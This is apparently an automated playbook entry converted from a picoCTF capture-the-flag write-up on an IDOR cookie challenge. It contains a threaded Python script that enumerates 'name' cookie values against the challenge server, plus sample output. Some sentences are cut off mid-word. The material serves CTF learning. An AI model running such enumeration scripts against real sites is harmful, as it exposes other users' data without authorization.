---
id: challenge-cookies-64e543
name: Cookies
description: Welcome to my another writeup! In this picoGym challenge, you'll learn: Exploiting IDOR (Insecure Direct Object Reference)! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [cookies, idor, unknown]
tools: [burpsuite, python]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-dc4700f87d46
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Cookies

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-dc4700f87d46.json` (`TECH-BEC0CFA2DF6207AD`)
**Source validation:** `imported`

## When to use

- Cookies
- idor
- Unknown

## Steps

### 1. Find the flag

Home page: View source page: In here, we see there's a "Home" link, which points to endpoint /reset. Then, we see a HTML comment, which says green = success, blue = info, yellow = warning, red = danger. After that, we see there's a form. When we clicked the "Search" button, it'll send a POST request to /search, with parameter name. Burp Suite HTTP history: When we visit the web application first time, it'll redirect us to /, and set a new cookie called name, with value -1. Let's try to search a

```python
#!/usr/bin/env python3

import requests
from threading import Thread
from time import sleep
from bs4 import BeautifulSoup

class Requester:
    def __init__(self, URL):
        self.URL = URL

    def sendRequest(self, name):
        header = {
            'Cookie': f'name={name}'
        }

        requestResult = requests.get(self.URL, headers=header)
        soup = BeautifulSoup(requestResult.text, 'html.parser')
        cookieContent = soup.find(class_='jumbotron').get_text().strip()
        
        if 'That is a cookie!' in requestResult.text:
            print(f'[+] Found valid name: {name}, response: {cookieContent}')
        else:
            print(f'[+] Maybe invalid name?: {name}, response: {cookieContent}')

def main():
    URL = 'http://mercury.picoctf.net:21485/check'
    requester = Requester(URL)

    for name in range(50):
        print(f'[*] Trying: {name}', end='\r')
        thread = Thread(target=requester.sendRequest, args=(name,))
        thread.start()
        sleep(0.1)

if __name__ == '__main__':
    main()
```

**Expected:** Home [...] [...] ... ┌[siunam♥earth]-(~/ctf/picoGym/Web-Exploitation)-[2023.03.03|17:42:17(HKT)] └> python3 cookies_enumerate_name.py [+] Found valid name: 0, response: I love snickerdoodle cookies! [+] Found valid name: 1, response: I love chocolate chip cookies! [+] Found valid name: 2, response: I love oatmeal raisin cookies! [+] Found valid name: 3, response: I love gingersnap cookies! [+] Found valid name: 4, response: I love shortbread cookies! [+] Found valid name: 5, response: I love pea

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
